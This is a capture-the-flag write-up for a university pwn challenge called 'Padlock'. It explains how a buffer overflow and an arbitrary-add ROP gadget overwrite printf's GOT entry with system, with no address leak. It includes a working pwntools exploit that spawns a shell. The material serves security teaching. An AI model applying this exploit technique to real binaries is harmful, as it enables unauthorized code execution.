# Padlock

**Category:** pwn / GOT overwrite via arbitrary-add primitive (no leak) · **Course:** Offensive Security (PoliTo)

## Challenge

The banner brags "No leaks today" — and it's right: there's no format string, no `puts`-your-own-address trick, nothing that hands back a runtime pointer. Instead the binary exposes an unusual gadget, `add_what_where: add %rsi, (%rdi); ret`, i.e. `*rdi += rsi`.

## Vulnerability

The distance between two libc symbols is a fixed constant — it doesn't move even under ASLR, because both symbols shift together when the library is relocated. So the challenge can be solved without ever leaking an address: just add the right constant onto a live GOT entry to turn it into `system`. Partial RELRO with lazy binding leaves `.got.plt` writable at runtime, which makes the add possible.

## Exploitation

Offset **88**, then three uses of the arbitrary-add gadget:

1. Build `"/bin/sh"` in the zeroed `.bss` `vault` buffer: `*vault += 0x00...2f6e69622f` (the packed string).
2. Turn `printf@got` into `system`: `*printf_got += (system - printf)`, the build-time libc constant `delta`.
3. Call `printf@plt` with `rdi = vault` — now actually `system("/bin/sh")`.

As in `solve.py`:

```python
offset = 88
delta  = (libc.sym['system'] - libc.sym['printf']) & 0xffffffffffffffff
binish = u64(b"/bin/sh\x00")

payload = flat(
    b"A" * offset,
    # *vault += "/bin/sh"
    p64(pop_rdi), p64(vault),
    p64(pop_rsi), p64(binish),
    p64(add_what_where),
    # *printf_got += (system - printf)  ->  printf@got becomes system
    p64(pop_rdi), p64(printf_got),
    p64(pop_rsi), p64(delta),
    p64(add_what_where),
    # printf(vault)  ->  system("/bin/sh")
    p64(pop_rdi), p64(vault),
    p64(ret),
    p64(printf_plt),
)
```

## Files

- `main.c` — challenge source
- `Makefile` — build recipe (`-fno-stack-protector -no-pie -fno-builtin-printf`, Partial RELRO + lazy binding so `.got.plt` stays writable)
- `padlock` — compiled challenge binary
- `libc.so.6` — target libc (needed to compute the `system - printf` offset)
- `solve.py` — working exploit (pwntools)

## Flag

`offsec{...redacted...}` — captured against the remote instance; redacted here per standard write-up etiquette.
